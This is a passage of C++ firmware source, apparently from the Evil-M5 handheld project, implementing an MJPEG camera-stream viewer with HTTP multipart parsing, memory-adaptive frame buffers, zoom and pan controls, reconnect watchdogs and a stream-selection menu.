      else if (cmd == "left")  return zoom_ > 1 ? MJ_PANL : MJ_PREV;
      else if (cmd == "right") return zoom_ > 1 ? MJ_PANR : MJ_NEXT;
      else if (cmd == "up")    { if (zoom_ > 1) return MJ_PANU; }
      else if (cmd == "down")  { if (zoom_ > 1) return MJ_PAND; }
      else if (cmd == "f" || cmd == "fill" || cmd == "native") { jpegScale_ = !jpegScale_; mjStatus(d, jpegScale_ ? "Fill screen" : "Native size", color::Yellow); }
    }
    Input* in = board().input; in->update();
    // Priority keys serviced in EVERY phase (connect / handshake / boundary / streaming),
    // not just inside the frame loop: 'z' cycles zoom, 'f' toggles fill<->native. BACK below
    // is likewise honoured in every phase so it always aborts the viewer cleanly.
    char kk = in->nextChar();
    if (kk == 'f' || kk == 'F') { jpegScale_ = !jpegScale_; mjStatus(d, jpegScale_ ? "Fill screen" : "Native size", color::Yellow); }
    else if (kk == 'z' || kk == 'Z') applyZoom(d);
    Nav n = in->next();
    if (n == Nav::BACK)  return MJ_BACK;
    if (n == Nav::SELECT && zoom_ <= 1) { applyZoom(d); return MJ_NONE; }   // nav-floor zoom (= 'z'); 'f' fill stays key/picker
    if (zoom_ > 1) {   // zoomed: the d-pad pans the view instead of switching streams
      if (n == Nav::LEFT)  return MJ_PANL;
      if (n == Nav::RIGHT) return MJ_PANR;
      if (n == Nav::UP)    return MJ_PANU;
      if (n == Nav::DOWN)  return MJ_PAND;
#if defined(EVIL_JOY_UP)
      if (n == Nav::SELECT) { applyZoom(d); return MJ_NONE; }   // AWOK Mini joystick: centre CYCLES zoom (x2->x4->x1) even when zoomed; no 'z' key, the 4 dirs already pan
#else
      if (n == Nav::SELECT) return MJ_PANU;   // StickS3 (no UP): SELECT pans up (unused here otherwise)
#endif
      return MJ_NONE;
    }
    if (n == Nav::LEFT  || n == Nav::UP)   return MJ_PREV;   // UP/DOWN mirror cam switch (rotary/keyboardless, unzoomed)
    if (n == Nav::RIGHT || n == Nav::DOWN) return MJ_NEXT;
    return MJ_NONE;
  }

  // ---- viewer UI (V1 drawTopBar) ----
  void mjTopBar(Display& d, const String& left, float fps) {
    d.fillRect(0, 0, d.width(), TOPBAR_H, color::Black);
    d.setText(color::Cyan, color::Black, 1.0f); d.text(5, 1, left.c_str());
    char f[20]; snprintf(f, sizeof f, "%.1f FPS", fps);
    int tw = d.textWidth(f);
    d.setText(color::Yellow, color::Black, 1.0f); d.text(d.width() - tw - 2, 1, f);
    d.flush();
  }
  void mjStatus(Display& d, const char* s, Color c = color::White) {
    d.fillRect(0, TOPBAR_H, d.width(), 10, color::Black);
    d.setText(c, color::Black, 1.0f); d.text(2, TOPBAR_H, s); d.flush();
  }

  // Resolve `host` to an IP once, abortably and bounded, so the reconnect loop can
  // connect by numeric IP and never re-run a blocking DNS lookup. Returns 1 = ok
  // (out set), 0 = failed/timeout, -1 = aborted with BACK. Z stays live throughout
  // (mjPollNav services it); BACK ends the wait immediately.
  int mjResolveHost(Display& d, const String& host, IPAddress& out, uint32_t budgetMs) {
    if (out.fromString(host)) return 1;              // literal IP: instant, no DNS
    out = IPAddress((uint32_t)0);
    cctv_detail::g_mjDns.gen++;                       // invalidate any stale resolver task
    strncpy(cctv_detail::g_mjDns.host, host.c_str(), sizeof(cctv_detail::g_mjDns.host) - 1);
    cctv_detail::g_mjDns.host[sizeof(cctv_detail::g_mjDns.host) - 1] = 0;
    cctv_detail::g_mjDns.done = false; cctv_detail::g_mjDns.ok = false;
    TaskHandle_t th = nullptr;
    if (xTaskCreatePinnedToCore(cctv_detail::mjDnsTask, "mjdns", 3072, nullptr, 1, &th, 0) != pdPASS) {
      bool ok = WiFi.hostByName(host.c_str(), out); // degraded: resolve inline (may block once)
      return ok ? 1 : 0;
    }
    uint32_t t0 = millis();
    while (!cctv_detail::g_mjDns.done) {
      if (mjPollNav(d) == MJ_BACK) { cctv_detail::g_mjDns.gen++; return -1; }  // abandon; task self-deletes
      if (millis() - t0 > budgetMs) { cctv_detail::g_mjDns.gen++; return 0; }  // bounded
      evilWdtFeed();
      delay(10);
    }
    if (cctv_detail::g_mjDns.ok) { out = cctv_detail::g_mjDns.ip; return 1; }
    return 0;
  }

  // Returns true -> back to the selection menu; false -> stream switched
  // (selStream_ already advanced), caller relaunches. V1 mjpegViewerFS_impl.
  bool mjpegViewer(Display& d, const String& url, const String& label) {
    if (!wifiReady(d)) return true;   // ensure WiFi before the blocking stream connect (no 8s freeze with no link)
    MjUrl up;
    if (!mjParseUrl(url, up) || up.https) return true;   // https unsupported (V1)

    // Resolve the host ONCE, abortably, before the reconnect loop. connect(host,...)
    // re-runs a synchronous DNS lookup that ignores its timeout arg every iteration
    // (see MjDnsJob); doing it once up front and connecting by IP keeps BACK live.
    IPAddress hostIp((uint32_t)0);
    mjStatus(d, (String("Resolving ") + up.host + "...").c_str(), color::Yellow);
    int rr = mjResolveHost(d, up.host, hostIp, 8000);
    if (rr < 0) return true;                                         // BACK during resolve
    if (rr == 0) { mjStatus(d, "DNS failed -> menu", color::Red); delay(1200); return true; }

    // The off-screen canvas is already dropped by the caller (runViewer / runDirectViewer set
    // setAutoBuffer(false)+endBuffer before this), so frames decode straight to the panel and that
    // ~17-31K is free for the frame buffer. Not re-toggled here, to leave the caller's state intact.
    char*    line = (char*)malloc(768);
    // Adaptive frame buffer: this PSRAM-less heap fragments below ~30K once WiFi is up,
    // so a fixed 48K malloc failed ('Low memory' -> viewer never streamed). Grab the
    // largest block that actually fits (40/32/24/16K); frames bigger than it are dropped.
    // The default 160x120 stream fits comfortably even in 16K.
    size_t cap = 0; uint8_t* buf = nullptr;
    if (board().caps & CAP_PSRAM) {
      // High-def path: a large SPIRAM buffer holds a high-resolution (up to 720p) MJPEG JPEG
      // frame, so the higher RES_LIST entries decode + scale to the panel with coherent FPS.
      // A 720p MJPEG frame is ~80-200K; 512K leaves ample headroom. SPIRAM frees the internal
      // heap for lwIP/decoder. Falls through to the internal adaptive buffer if SPIRAM is full.
      const size_t PCAP = 512u * 1024u;
      buf = (uint8_t*)heap_caps_malloc(PCAP, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
      if (buf) { cap = PCAP; Serial.printf("[MJPEG] PSRAM frame buffer %uK (high-res enabled)\n", (unsigned)(PCAP / 1024)); }
    }
    if (!buf) {
      // Start from what actually fits (largest block minus ~8K headroom for lwIP/decoder), max 64K.
      // Leave ~9K of TOTAL free heap for lwIP pbufs + the 3.9K JPEG decoder pool, and stay
      // 1K under the largest block; that was 16K with an 8K block margin, just under a 640x480 frame.
      size_t lb = ESP.getMaxAllocHeap(), fr = ESP.getFreeHeap();
      size_t top = lb > 1024u ? lb - 1024u : 0;
      if (fr > 9u * 1024u && top > fr - 9u * 1024u) top = fr - 9u * 1024u;
      if (top < 12u * 1024u) top = 12u * 1024u;
      if (top > 64u * 1024u) top = 64u * 1024u;
      top &= ~(size_t)1023;
      for (size_t t = top; t >= 12u * 1024u; t -= 4u * 1024u) { buf = (uint8_t*)malloc(t); if (buf) { cap = t; break; } }
    }
    oversize_ = 0;
    if (!line || !buf) { free(line); free(buf); mjStatus(d, "Low memory (viewer)", color::Red); Serial.println("[MJPEG] OOM: no frame buffer"); delay(1200); return true; }
    Serial.printf("[MJPEG] url=%s buf=%uK heap=%uK\n", url.c_str(), (unsigned)(cap/1024), (unsigned)(ESP.getFreeHeap()/1024));

    bool exitToMenu = false; int switchDelta = 0;
    int  mjDeadReconnects = 0; bool mjGotAnyFrame = false;   // #70: dead-stream give-up watchdog
    const int vx = 0, vy = TOPBAR_H, vw = d.width(), vh = d.height() - TOPBAR_H;
    d.fillRect(vx, vy, vw, vh, color::Black); d.flush();

    while (!exitToMenu && switchDelta == 0) {
      WiFiClient client; client.setTimeout(1);
      mjStatus(d, "Stream connect...");
      // BACK is honoured right before the one blocking call (client.connect): a user mashing
      // BACK while reconnect-looping on a dead host exits now instead of waiting out the connect.
      if (mjPollNav(d) == MJ_BACK) { exitToMenu = true; break; }

      uint32_t ready_deadline = millis() + cctv_detail::STREAM_READY_TIMEOUT_MS;
      // Connect by the pre-resolved IP: fully bounded by CONNECT_TO_MS (no hidden DNS),
      // so a dead host spins connect(3s) -> poll BACK -> retry with BACK serviced each lap.
      if (!client.connect(hostIp, up.port, cctv_detail::CONNECT_TO_MS)) {
        Serial.printf("[MJPEG] connect FAILED %s:%u (%s)\n", up.host.c_str(), up.port, hostIp.toString().c_str());
        // #70: the TCP-connect-failed path also counts toward the dead-stream give-up.
        // Previously only the post-connect reconnect paths incremented the counter, so a
        // camera that REFUSES/times-out the TCP connect (user's "Golf Castell") looped here
        // forever at "Stream connect..." and never bailed to the menu. Now it does.
        if (!mjGotAnyFrame && ++mjDeadReconnects >= cctv_detail::STREAM_MAX_DEAD_RECONNECTS) {
          Serial.printf("[MJPEG] dead stream %s:%u -> menu (connect failed %d times)\n", up.host.c_str(), up.port, mjDeadReconnects);
          mjStatus(d, "Camera muette -> menu", color::Red); delay(1400);
          free(line); free(buf); return true;
        }
        if (mjPollNav(d) == MJ_BACK) { exitToMenu = true; break; }
        delay(200); continue;
      }
      Serial.printf("[MJPEG] connected %s:%u\n", up.host.c_str(), up.port);

      // HTTP GET (V1 request headers)
      String req;
      req += "GET " + up.path + " HTTP/1.1\r\n";
      req += "Host: " + up.host + ":" + String(up.port) + "\r\n";
      req += "User-Agent: Evil-M5-MJPEG\r\n";
      req += "Accept: multipart/x-mixed-replace, image/jpeg\r\n";
      req += "Connection: keep-alive\r\n\r\n";
      client.print(req);

      bool reconnect = false;

      // ---- status line (deadline 5s) ----
      bool haveStatus = false;
      while (!haveStatus) {
        if (mjReadLine(client, line, 768) > 0) { haveStatus = true; break; }
        if (millis() > ready_deadline) { mjStatus(d, "Timeout 5s (status)", color::Red); reconnect = true; break; }
        MjNav nv = mjPollNav(d);
        if (nv == MJ_BACK) { client.stop(); free(line); free(buf); return true; }
        if (nv == MJ_PREV) { switchDelta = -1; client.stop(); break; }
        if (nv == MJ_NEXT) { switchDelta = +1; client.stop(); break; }
        delay(5);
      }
      if (switchDelta != 0) break;
      if (!reconnect) {
        if (strncmp(line, "HTTP/1.1 200", 12) && strncmp(line, "HTTP/1.0 200", 12)) {
          client.stop();
          String st = String(line); st.trim();
          mjStatus(d, (st + " -> menu").c_str(), color::Red); delay(1200);
          free(line); free(buf); return true;   // HTTP error -> back to menu (V1)
        }
      }
      if (reconnect) {
        client.stop();
        // #70: same dead-stream give-up as the frame-loop path below, so a camera
        // that stalls at the status/headers/boundary handshake also bails to the menu
        // after STREAM_MAX_DEAD_RECONNECTS tries instead of looping forever.
        if (!mjGotAnyFrame && ++mjDeadReconnects >= cctv_detail::STREAM_MAX_DEAD_RECONNECTS) {
          Serial.printf("[MJPEG] dead stream %s:%u -> menu (no frame after %d tries)\n", up.host.c_str(), up.port, mjDeadReconnects);
          mjStatus(d, "Camera muette -> menu", color::Red); delay(1400);
          free(line); free(buf); return true;
        }
        mjStatus(d, "Reconnexion...", color::Yellow); delay(250); continue;
      }

      // ---- headers (deadline 5s): find multipart boundary ----
      String boundary;
      int hdrCount = 0;
      while (true) {
        int n = mjReadLine(client, line, 768);
        if (n > 0) {
          if (++hdrCount > 256) break;   // runaway HTTP headers (data-available path had no deadline) -> stop; boundary-sniff handles the rest
          String hLow = String(line); hLow.toLowerCase();
          if (hLow.startsWith("content-type:")) {
            String ct = String(line);
            String low = ct; low.toLowerCase();
            int p = low.indexOf("boundary=");
            if (p >= 0) {
              String val = ct.substring(p + 9);
              int sc = val.indexOf(';'); if (sc >= 0) val = val.substring(0, sc);
              val.trim();
              if (val.startsWith("\"") && val.endsWith("\"") && val.length() >= 2) val = val.substring(1, val.length() - 1);
              if (!val.startsWith("--")) val = "--" + val;
              boundary = val;
            }
          }
        } else if (n == 0) {
          break;   // blank line -> end of headers
        } else {
          if (client.available() == 0) {
            if (millis() > ready_deadline) { mjStatus(d, "Timeout 5s (headers)", color::Red); reconnect = true; }
            else {
              MjNav nv = mjPollNav(d);
              if (nv == MJ_BACK) { client.stop(); free(line); free(buf); return true; }
              if (nv == MJ_PREV) { switchDelta = -1; client.stop(); break; }
              if (nv == MJ_NEXT) { switchDelta = +1; client.stop(); break; }
              delay(5); continue;
            }
          }
          break;   // data available -> end of headers
        }
        if (!line[0]) break;   // blank line -> end of headers
      }
      if (switchDelta != 0) break;
      if (reconnect) {
        client.stop();
        // #70: same dead-stream give-up as the frame-loop path below, so a camera
        // that stalls at the status/headers/boundary handshake also bails to the menu
        // after STREAM_MAX_DEAD_RECONNECTS tries instead of looping forever.
        if (!mjGotAnyFrame && ++mjDeadReconnects >= cctv_detail::STREAM_MAX_DEAD_RECONNECTS) {
          Serial.printf("[MJPEG] dead stream %s:%u -> menu (no frame after %d tries)\n", up.host.c_str(), up.port, mjDeadReconnects);
          mjStatus(d, "Camera muette -> menu", color::Red); delay(1400);
          free(line); free(buf); return true;
        }
        mjStatus(d, "Reconnexion...", color::Yellow); delay(250); continue;
      }

      // ---- sniff boundary if the header did not carry it (deadline 5s) ----
      bool alreadySyncedFirstPart = false;
      if (!boundary.length()) {
        while (true) {
          int n = mjReadLine(client, line, 768);
          if (n > 0) {
            if (line[0] == '-' && line[1] == '-') { boundary = String(line); boundary.trim(); alreadySyncedFirstPart = true; break; }
          } else {
            if (millis() > ready_deadline) { mjStatus(d, "Timeout 5s (boundary)", color::Red); reconnect = true; break; }
            MjNav nv = mjPollNav(d);
            if (nv == MJ_BACK) { client.stop(); free(line); free(buf); return true; }
            if (nv == MJ_PREV) { switchDelta = -1; client.stop(); break; }
            if (nv == MJ_NEXT) { switchDelta = +1; client.stop(); break; }
            delay(5);
          }
        }
      }
      if (switchDelta != 0) break;
      if (reconnect) {
        client.stop();
        // #70: same dead-stream give-up as the frame-loop path below, so a camera
        // that stalls at the status/headers/boundary handshake also bails to the menu
        // after STREAM_MAX_DEAD_RECONNECTS tries instead of looping forever.
        if (!mjGotAnyFrame && ++mjDeadReconnects >= cctv_detail::STREAM_MAX_DEAD_RECONNECTS) {
          Serial.printf("[MJPEG] dead stream %s:%u -> menu (no frame after %d tries)\n", up.host.c_str(), up.port, mjDeadReconnects);
          mjStatus(d, "Camera muette -> menu", color::Red); delay(1400);
          free(line); free(buf); return true;
        }
        mjStatus(d, "Reconnexion...", color::Yellow); delay(250); continue;
      }

      // clear the status strip; set up topbar + FPS
      d.fillRect(0, TOPBAR_H, d.width(), 10, color::Black);
      uint32_t fpsT0 = millis(); uint32_t fpsFrames = 0; float lastFPS = 0.0f;
      String left = label + "  " + cctv_detail::RES_LIST[selResIdx_] + "  c=" + String(selComp_);
      mjTopBar(d, left, lastFPS);
      uint32_t lastDataMs = millis();

      // ========== frame loop ==========
      while (!exitToMenu && switchDelta == 0) {
        MjNav nv = mjPollNav(d);
        if (nv == MJ_BACK) { exitToMenu = true; break; }
        if (nv == MJ_PREV) { switchDelta = -1; break; }
        if (nv == MJ_NEXT) { switchDelta = +1; break; }
        // Zoomed: the d-pad pans. Pan is a fraction (-1..+1) of the off-screen margin, so the view
        // stays on the same area when the zoom level changes (zoom into where you panned to).
        if (nv == MJ_PANL) { panFx_ -= 0.34f; if (panFx_ < -1) panFx_ = -1; }
        if (nv == MJ_PANR) { panFx_ += 0.34f; if (panFx_ >  1) panFx_ =  1; }
        if (nv == MJ_PANU) { panFy_ -= 0.34f; if (panFy_ < -1) panFy_ = -1; }
        if (nv == MJ_PAND) { panFy_ += 0.34f; if (panFy_ >  1) panFy_ =  1; }
        // 'f' (fill<->native) and 'z' (zoom) are now serviced inside mjPollNav(), so they
        // respond in every phase (connect/handshake/stream), not only here.

        if (millis() - lastDataMs > cctv_detail::STREAM_NO_DATA_TIMEOUT_MS) {
          Serial.printf("[MJPEG] no-data watchdog %lums -> reconnect\n", (unsigned long)(millis() - lastDataMs));
          mjStatus(d, "No data 5s -> reconnect", color::Yellow); reconnect = true; break;
        }

        // sync boundary
        bool synced = alreadySyncedFirstPart; alreadySyncedFirstPart = false;
        if (!synced) {
          uint32_t syncT0 = millis();
          while (true) {
            int n = mjReadLine(client, line, 768);
            if (n < 0) {   // next part not here yet: wait (abortable) up to the no-data watchdog
              if (!client.connected() || millis() - lastDataMs > cctv_detail::STREAM_NO_DATA_TIMEOUT_MS) break;
              MjNav sv = mjPollNav(d);
              if (sv == MJ_BACK) { exitToMenu = true; break; }
              if (sv == MJ_PREV) { switchDelta = -1; break; }
              if (sv == MJ_NEXT) { switchDelta = +1; break; }
              continue;
            }
            lastDataMs = millis();
            if (n > 0 && String(line).startsWith(boundary)) { synced = true; break; }
            // Data is flowing but never matches the boundary (a camera whose real part delimiter
            // differs from the advertised Content-Type boundary). lastDataMs keeps refreshing, so the
            // no-data watchdog never fires -> poll BACK and enforce an absolute resync deadline here,
            // otherwise this loop spins forever with input dead.
            { MjNav sv = mjPollNav(d);
              if (sv == MJ_BACK) { exitToMenu = true; break; }
              if (sv == MJ_PREV) { switchDelta = -1; break; }
              if (sv == MJ_NEXT) { switchDelta = +1; break; } }
            if (millis() - syncT0 > cctv_detail::STREAM_NO_DATA_TIMEOUT_MS) { reconnect = true; break; }
          }
          if (exitToMenu || switchDelta != 0) break;
          if (!synced) { reconnect = true; break; }
        }

        // part headers
        size_t contentLen = 0; bool haveLen = false; bool headerEnd = false; int hdrLines = 0;
        while (true) {
          int n = mjReadLine(client, line, 768);
          if (n < 0) { if (!client.connected() || millis() - lastDataMs > cctv_detail::STREAM_NO_DATA_TIMEOUT_MS) break; continue; }
          lastDataMs = millis();
          if (++hdrLines > 128) break;   // runaway part header (data flowing, no blank terminator) -> headerEnd stays false -> reconnect
          if (String(line).startsWith(boundary)) continue;
          if (!line[0]) { headerEnd = true; break; }
          String hl = String(line); hl.toLowerCase();
          if (hl.startsWith("content-length:")) { contentLen = hl.substring(15).toInt(); haveLen = contentLen > 0; }
        }
        if (!headerEnd) { reconnect = true; break; }

        // read the frame into the RAM buffer
        bool ok = true; size_t totalWritten = 0;
        if (haveLen && contentLen > 0) {
          if (contentLen > cap) {
            // Oversize for our RAM buffer: drain and skip THIS frame, keep the session. Reconnecting
            // here (old behaviour) looped forever on a high-res camera where every frame is too big.
            size_t remain = contentLen; uint32_t t0 = millis();
            while (remain > 0 && millis() - t0 < cctv_detail::MJPEG_FRAME_DEADLINE_MS) {
              size_t want = remain > cap ? cap : remain;
              size_t got = mjReadN(client, buf, want, cctv_detail::READ_CHUNK_DEADLINE_MS);
              if (got == 0) break;
              remain -= got; lastDataMs = millis();
            }
            if (remain > 0) { reconnect = true; break; }
            if (++oversize_ == 1 || (oversize_ % 20) == 0) {
              char m[48]; snprintf(m, sizeof m, "Frame %uK > buf %uK: lower res", (unsigned)(contentLen / 1024), (unsigned)(cap / 1024));
              mjStatus(d, m, color::Red);
              Serial.printf("[MJPEG] frame %uB > cap %uB, skipped (%u so far)\n", (unsigned)contentLen, (unsigned)cap, (unsigned)oversize_);
            }
            continue;
          }
          size_t remain = contentLen; uint32_t frameStart = millis();
          while (remain > 0) {
            MjNav fv = mjPollNav(d);
            if (fv == MJ_BACK) { exitToMenu = true; ok = false; break; }
            if (fv == MJ_PREV) { switchDelta = -1; ok = false; break; }
            if (fv == MJ_NEXT) { switchDelta = +1; ok = false; break; }
            if (millis() - frameStart > cctv_detail::MJPEG_FRAME_DEADLINE_MS) { ok = false; break; }
            size_t toRead = (remain > cctv_detail::IO_CHUNK) ? cctv_detail::IO_CHUNK : remain;
            size_t got = mjReadN(client, buf + totalWritten, toRead, cctv_detail::READ_CHUNK_DEADLINE_MS);
            if (got == 0) { ok = false; break; }
            lastDataMs = millis(); totalWritten += got; remain -= got;
          }
        } else {
          bool lastFF = false; uint32_t waitStart = millis(); uint32_t frameStart = millis();
          while (true) {
            MjNav fv = mjPollNav(d);
            if (fv == MJ_BACK) { exitToMenu = true; ok = false; break; }
            if (fv == MJ_PREV) { switchDelta = -1; ok = false; break; }
            if (fv == MJ_NEXT) { switchDelta = +1; ok = false; break; }
            if (totalWritten >= cap || millis() - frameStart > cctv_detail::MJPEG_FRAME_DEADLINE_MS) { ok = false; break; }
            int avail = client.available();
            int want = (avail > 0) ? avail : 1;
            if (want > (int)cctv_detail::IO_CHUNK) want = (int)cctv_detail::IO_CHUNK;
            if ((size_t)want > cap - totalWritten) want = (int)(cap - totalWritten);
            int r = client.read(buf + totalWritten, want);
            if (r <= 0) { if (millis() - waitStart > cctv_detail::READ_CHUNK_DEADLINE_MS) { ok = false; break; } delay(1); continue; }
            waitStart = millis(); lastDataMs = millis();
            int endIdx = -1;
            for (int i = 0; i < r; ++i) { uint8_t b = buf[totalWritten + i]; if (lastFF && b == 0xD9) { endIdx = i; break; } lastFF = (b == 0xFF); }
            totalWritten += (endIdx >= 0) ? (size_t)(endIdx + 1) : (size_t)r;
            if (endIdx >= 0) break;   // EOI
          }
        }
        if (!ok || totalWritten < 32) { if (!exitToMenu && switchDelta == 0) reconnect = true; break; }

        // render the frame scaled to FILL the viewport (drawJpg w,h scale via M5GFX),
        // aspect-preserving (letterboxed) so it uses the whole screen like V1's zoomed
        // sprite. jpegScale_==0 (default) = fit-fill; a native-size fallback if size unknown.
        int jw = 0, jh = 0;
        if (jpegScale_ && mjJpegSizeMem(buf, totalWritten, jw, jh) && jw > 0 && jh > 0) {
          // Stretch to the WHOLE viewport (edge to edge, no black side bars): independent X/Y
          // scales. The aspect-kept fit left ~38px black bars each side for a 4:3 camera.
          float sx = (float)vw / (float)jw * zoom_, sy = (float)vh / (float)jh * zoom_;
          if (zoom_ <= 1) {
            // Tab5/P4: hardware PPA scale straight into the framebuffer (frees the ~290ms software
            // upscale). Falls back to the software stretch on any board/frame PPA can't handle.
            if (!d.drawJpgHwScaled(buf, totalWritten, jw, jh, vx, vy, vw, vh))
              d.drawJpgScaled(buf, totalWritten, vx, vy, sx, sy);
          }
          else {
            // crop a window out of the scaled frame. margin = off-screen pixels per side; the pan
            // fraction (-1 left .. 0 centre .. +1 right) slides the window across the full margin.
            float marginX = (jw * sx - vw) / 2.0f, marginY = (jh * sy - vh) / 2.0f;
            int offX = (int)(marginX * (1.0f + panFx_)), offY = (int)(marginY * (1.0f + panFy_));
            if (offX < 0) offX = 0; if (offY < 0) offY = 0;
            d.drawJpgRegion(buf, totalWritten, vx, vy, vw, vh, offX, offY, sx, sy);
          }
        } else {
          int px = vx, py = vy;
          if (mjJpegSizeMem(buf, totalWritten, jw, jh)) { px = vx + (vw - jw) / 2; if (px < vx) px = vx; py = vy + (vh - jh) / 2; if (py < vy) py = vy; }
          d.drawJpg(buf, totalWritten, px, py);
        }
        d.flush();
        mjGotAnyFrame = true; mjDeadReconnects = 0;   // #70: a real frame decoded -> stream is alive
        // The no-data watchdog measures NETWORK silence, not our own work. A high-res (720p) decode
        // + scaled blit + full-canvas flush can take several seconds on the P4; without this reset
        // that render time counts against STREAM_NO_DATA_TIMEOUT_MS and trips a bogus reconnect at
        // the top of the next iteration (user: 720p viewer "freezes" = connect -> ~2 frames ->
        // reconnect loop). Restart the silence window AFTER the render so only a truly silent camera
        // reconnects.
        lastDataMs = millis();

        // FPS (1x/s)
        fpsFrames++;
        uint32_t now = millis();
        if (now - fpsT0 >= 1000) { lastFPS = fpsFrames * 1000.0f / (float)(now - fpsT0); fpsFrames = 0; fpsT0 = now; mjTopBar(d, left, lastFPS);
          Serial.printf("[MJPEG] %.1f fps, frame %uB %dx%d\n", lastFPS, (unsigned)totalWritten, jw, jh); }
      } // frame loop

      client.stop();

      if (reconnect && !exitToMenu && switchDelta == 0) {
        // #70: dead-stream give-up. A camera that answers the TCP connect but never
        // delivers a decodable frame (user's "Golf Castell") used to loop here forever;
        // after STREAM_MAX_DEAD_RECONNECTS attempts with no frame ever decoded, bail to
        // the camera menu instead of hanging (press BACK still works at any time).
        if (!mjGotAnyFrame && ++mjDeadReconnects >= cctv_detail::STREAM_MAX_DEAD_RECONNECTS) {
          Serial.printf("[MJPEG] dead stream %s:%u -> menu (no frame after %d tries)\n", up.host.c_str(), up.port, mjDeadReconnects);
          mjStatus(d, "Camera muette -> menu", color::Red); delay(1400);
          free(line); free(buf); return true;
        }
        if (mjPollNav(d) == MJ_BACK) { free(line); free(buf); return true; }
        mjStatus(d, "Reconnexion...", color::Yellow);
        for (uint16_t t = 0; t < 250; t += 20) { delay(20); if (mjPollNav(d) == MJ_BACK) { free(line); free(buf); return true; } }
        continue;
      }
    } // session loop

    free(line); free(buf);
    if (switchDelta != 0) {
      if (streamCount() > 0) selStream_ = (selStream_ + switchDelta + streamCount()) % streamCount();
      return false;   // relaunch on the switched stream (no menu)
    }
    return true;      // back to menu
  }

  // Selection menu (V1 runMenu), rebuilt as a navigable LIST so every device reaches
  // every setting with UP/DOWN + SELECT alone. That is the only control scheme the
  // 2-button StickS3 can drive (no LEFT/RIGHT chord, no letter keys without the picker);
  // the old screen gated resolution behind the 'r' key and stream behind LEFT/RIGHT, both
  // unreachable there, so res could not be changed on keyboard-less boards at all.
  // Scheme: UP/DOWN move the row cursor (wrap, so DOWN alone reaches every row on a
  // 2-button stick); SELECT cycles the focused value, or launches on the Launch row;
  // LEFT/RIGHT still fine-adjust the focused value where the device has them (Cardputer
  // d-pad, 3-button UP/DOWN+SEL chord, CYD swipe) and 'r' still cycles resolution on a
  // keyboard. Returns true=launch, false=back to parent.
  bool mjpegMenu(Display& d) {
    Input* in = board().input;
    if (streamCount() == 0) {
      d.clear(color::Black);
      d.setText(color::Cyan, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 2), "MJPEG Viewer - MENU");
      d.setText(color::Red, color::Black, lay::body(d));  d.text(lay::px(d, 2), lay::px(d, 18), "No stream in CCTV_live.txt");
      d.setText(color::Yellow, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 30), "BACK: Return");
      d.flush();
      for (;;) { in->update(); Nav n = in->next(); if (n == Nav::BACK) return false; delay(20); }
    }
    if (selStream_ >= streamCount()) selStream_ = 0;

    const int ROWS = 4;      // 0=Stream  1=Res  2=Comp  3=Launch
    int row = 0; bool dirty = true;
    for (;;) {
      if (dirty) {
        d.clear(color::Black);
        d.setText(color::Cyan, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 2), "MJPEG Viewer - MENU");
        char b[96];
        for (int i = 0; i < ROWS; i++) {
          int y = lay::px(d, 18) + i * lay::px(d, 12); bool s = (i == row);
          if (s) { d.fillRect(0, y, d.width(), lay::px(d, 12), theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::body(d)); }
          else   { d.setText(color::White, color::Black, lay::body(d)); }
          switch (i) {
            case 0: snprintf(b, sizeof b, "Stream [%d/%d] %.16s", selStream_ + 1, streamCount(), streams_[selStream_].name.c_str()); break;
            case 1: snprintf(b, sizeof b, "Res.  %s", cctv_detail::RES_LIST[selResIdx_]); break;
            case 2: snprintf(b, sizeof b, "Comp. %d", selComp_); break;
            default: snprintf(b, sizeof b, ">> LANCER <<"); break;
          }
          d.text(lay::px(d, 4), y, b);
        }
        d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
        d.text(lay::px(d, 2), d.height() - lay::px(d, 10), "^v:ligne  OK:change/go  BACK");
        d.flush(); dirty = false;
      }
      in->update();
      Nav n = in->next();
      char c = in->nextChar();
      if (n == Nav::BACK) return false;
      if (n == Nav::UP)   { row = (row + ROWS - 1) % ROWS; dirty = true; }
      if (n == Nav::DOWN) { row = (row + 1) % ROWS; dirty = true; }
      // 'r' cycles resolution regardless of focus (keyboard muscle memory, V1 parity).
      if (c == 'r' || c == 'R') { selResIdx_ = (selResIdx_ + 1) % resCount(); dirty = true; }
      // LEFT/RIGHT fine-adjust the focused value where the device has them.
      bool inc = (n == Nav::RIGHT), dec = (n == Nav::LEFT);
      if (inc || dec) {
        if (row == 0)      { selStream_ = (selStream_ + (inc ? 1 : streamCount() - 1)) % streamCount(); dirty = true; }
        else if (row == 1) { selResIdx_ = (selResIdx_ + (inc ? 1 : resCount() - 1)) % resCount(); dirty = true; }
        else if (row == 2) { selComp_ += inc ? 5 : -5;
                             if (selComp_ > cctv_detail::COMP_MAX) selComp_ = cctv_detail::COMP_MAX;
                             if (selComp_ < cctv_detail::COMP_MIN) selComp_ = cctv_detail::COMP_MIN; dirty = true; }
      }
      if (n == Nav::SELECT) {
        if (row == 3) return true;                                                          // Launch
        else if (row == 0) { selStream_ = (selStream_ + 1) % streamCount(); dirty = true; }
        else if (row == 1) { selResIdx_ = (selResIdx_ + 1) % resCount(); dirty = true; }
        else if (row == 2) { selComp_ += 10; if (selComp_ > cctv_detail::COMP_MAX) selComp_ = cctv_detail::COMP_MIN; dirty = true; }  // coarse wrap (2-button fallback)
      }
      delay(8);
    }
  }

  // GUI launch (menu item): select-then-view loop (V1 runCCTV_MJPEGViewer).
  void runViewer(Display& d) {
    if (!wifiReady(d)) return;
    if (WiFi.localIP().toString() == "0.0.0.0") { waitAndReturn(d, "Not connected..."); return; }
    if (!loadStreams()) loadFallback();
    mjpegSerialList();
    while (true) {
      // The selection menu stays on the NORMAL (buffered) canvas. On the Tab5 the
      // permanent 1280x720 canvas makes it instant; drawing it in video mode
      // (direct to the DSI panel) turned every row redraw into a full-screen panel
      // push (~300ms+) and read as a freeze on entering the menu.
      bool launch = mjpegMenu(d);
      if (!launch) return;
      if (streamCount() == 0) return;
      // Video mode ONLY around live playback: V1 drew the stream direct to the
      // screen. Drop any auto-buffer / off-screen canvas so frames blit straight
      // to the panel and the ~32K (921K on Tab5) canvas is freed for the frame buffer.
      d.setAutoBuffer(false); d.endBuffer();
      d.beginVideo();   // Tab5: draw frames straight to the panel (no 921KB full-canvas push/frame)
      while (true) {
